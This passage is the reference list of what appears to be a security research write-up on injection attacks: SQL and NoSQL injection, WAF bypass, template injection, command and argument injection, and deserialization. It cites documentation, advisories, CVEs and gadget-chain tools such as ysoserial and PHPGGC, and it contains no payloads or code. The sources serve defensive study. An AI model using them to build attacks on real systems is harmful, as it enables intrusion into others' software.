- MSSQL `OPENROWSET(BULK)` — https://learn.microsoft.com/en-us/sql/t-sql/functions/openrowset-bulk-transact-sql
- PortSwigger blind SQLi — https://portswigger.net/web-security/sql-injection/blind
- PortSwigger SQLi cheat sheet — https://portswigger.net/web-security/sql-injection/cheat-sheet
- OWASP SQLi prevention — https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html

**WAF**

- OWASP CRS `REQUEST-942-APPLICATION-ATTACK-SQLI.conf` — https://github.com/coreruleset/coreruleset/blob/main/rules/REQUEST-942-APPLICATION-ATTACK-SQLI.conf (rules 942011–942560; transforms; comments)
- Cloudflare managed rules (body size, CRS) — https://developers.cloudflare.com/waf/managed-rules/
- AWS WAF oversize components — https://docs.aws.amazon.com/waf/latest/developerguide/waf-oversize-request-components.html
- Claroty Team82, JSON-based SQL WAF bypass (2022-12-08) — https://claroty.com/team82/research/js-on-security-off-abusing-json-based-sql-to-bypass-waf

**NoSQL / LDAP / XPath**

- MongoDB `$where` — https://www.mongodb.com/docs/manual/reference/operator/query/where/
- MongoDB config (`security.javascriptEnabled`, default true) — https://www.mongodb.com/docs/manual/reference/configuration-options/
- OWASP NoSQL Security Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/NoSQL_Security_Cheat_Sheet.html
- CouchDB `_find` / selector syntax — https://docs.couchdb.org/en/stable/api/database/find.html
- Elasticsearch scripting security — https://www.elastic.co/guide/en/elasticsearch/reference/current/modules-scripting-security.html
- Elasticsearch search templates — https://www.elastic.co/docs/solutions/search/search-templates
- Redis `CONFIG SET` — https://redis.io/docs/latest/commands/config-set/ ; `EVAL` — https://redis.io/docs/latest/commands/eval/
- CVE-2025-49844 (Redis Lua UAF) — https://nvd.nist.gov/vuln/detail/CVE-2025-49844 (2025-10-03)
- RFC 4515 (LDAP filter string representation) — https://www.rfc-editor.org/rfc/rfc4515.txt
- OWASP LDAP injection prevention — https://cheatsheetseries.owasp.org/cheatsheets/LDAP_Injection_Prevention_Cheat_Sheet.html
- XPath 1.0 spec (`Literal`, core functions) — https://www.w3.org/TR/1999/REC-xpath-19991116/

**SSTI**

- Jinja sandbox — https://jinja.palletsprojects.com/en/stable/sandbox/
- CVE-2024-56326 / GHSA-q2x7-8rv6-6q7h (2024-12-23) — https://github.com/advisories/GHSA-q2x7-8rv6-6q7h
- CVE-2025-27516 / GHSA-cpwx-vrp4-4pq7 (2025-03-05) — https://github.com/advisories/GHSA-cpwx-vrp4-4pq7
- Twig sandbox tag — https://twig.symfony.com/doc/3.x/tags/sandbox.html ; Twig template globals (`_self`) — https://twig.symfony.com/doc/3.x/templates.html
- Twig advisories 2026 (CVE-2026-49981, -48805..-48808, -47732) — GitHub advisory sweep, `twig/twig`
- FreeMarker `Configurable.setNewBuiltinClassResolver` (default `UNRESTRICTED_RESOLVER`) — https://freemarker.apache.org/docs/api/freemarker/core/Configurable.html
- CVE-2026-84939 (FreeMarker path traversal) — https://nvd.nist.gov/vuln/detail/CVE-2026-84939 (2026-09-10)
- Velocity user guide (`SecureUberspector`) — https://velocity.apache.org/engine/2.3/user-guide.html
- SpEL `SimpleEvaluationContext` javadoc — https://docs.spring.io/spring-framework/docs/current/javadoc-api/org/springframework/expression/spel/support/SimpleEvaluationContext.html
- Thymeleaf analysis (precondition + `new[TAB]`) — https://snyk.io/blog/thymeleaf-injection (2026-04-29)
- CVE-2026-40478 — https://nvd.nist.gov/vuln/detail/CVE-2026-40478 (2026-04-15) ; CVE-2026-41901 — https://nvd.nist.gov/vuln/detail/CVE-2026-41901 (2026-05-12)
- Pebble escaping guide — https://pebbletemplates.io/wiki/guide/escaping/ (autoescape is XSS-only)
- Handlebars CVE-2026-106446 — https://nvd.nist.gov/vuln/detail/CVE-2026-106446 (2026-10-06) ; advisory sweep `handlebars`
- EJS CVE-2022-29078 — https://nvd.nist.gov/vuln/detail/CVE-2022-29078 (2022-04-25) ; CVE-2024-33883 — advisory sweep `ejs`
- Smarty security policy API — https://smarty-php.github.io/smarty/stable/api/security
- Mako syntax (arbitrary Python blocks) — https://www.makotemplates.org/docs/syntax.html

**Command / argument injection**

- curl man page — https://curl.se/docs/manpage.html
- git-clone — https://git-scm.com/docs/git-clone ; git-remote-ext — https://git-scm.com/docs/git-remote-ext ; git-config (`protocol.ext.allow`) — https://git-scm.com/docs/git-config
- GNU tar manual (`--to-command`, `--use-compress-program`) — https://www.gnu.org/software/tar/manual/tar.html
- rsync man page (`--rsh`, `-e`) — https://download.samba.org/pub/rsync/rsync.1
- ImageMagick policy.xml — https://raw.githubusercontent.com/ImageMagick/ImageMagick6/main/config/policy.xml
- CVE-2016-3714 (ImageTragick) — https://nvd.nist.gov/vuln/detail/CVE-2016-3714 (2016-05-05)
- ffmpeg protocols — https://ffmpeg.org/ffmpeg-protocols.html
- PortSwigger OS command injection — https://portswigger.net/web-security/os-command-injection

**Deserialization**

- ysoserial — https://github.com/frohoff/ysoserial ; ysoserial.net — https://github.com/pwntester/ysoserial.net ; PHPGGC — https://github.com/ambionics/phpggc
- PHP `unserialize` — https://www.php.net/manual/en/function.unserialize.php ; phar format — https://www.php.net/manual/en/phar.fileformat.phar.php ; phar objects — https://www.php.net/manual/en/phar.using.object.php
- Python pickle — https://docs.python.org/3/library/pickle.html
- Ruby Marshal — https://docs.ruby-lang.org/en/master/Marshal.html
- JEP 290 — https://openjdk.org/jeps/290 ; Java serialization filtering — https://docs.oracle.com/en/java/javase/17/core/serialization-filtering1.html
- Newtonsoft `TypeNameHandling` — https://www.newtonsoft.com/json/help/html/T_Newtonsoft_Json_TypeNameHandling.htm
- .NET 9 BinaryFormatter removal — https://learn.microsoft.com/en-us/dotnet/core/compatibility/serialization/9.0/binaryformatter-removal
- OWASP deserialization cheat sheet — https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html

**Advisory sweeps (GitHub Advisory API, 2026-11-27)** — used for version cutoffs and dates in §4.2:
`jinja2` (pip), `twig/twig` (composer), `org.freemarker:freemarker` (maven),
`org.apache.velocity:velocity-engine-core` (maven, 0 hits), `org.thymeleaf:thymeleaf` (maven),
`handlebars` (npm), `ejs` (npm), `smarty/smarty` (composer), `mako` (pip), `pebble` (0 hits),
plus NVD `services.nvd.nist.gov/rest/json/cves/2.0` lookups for the CVE IDs cited above.


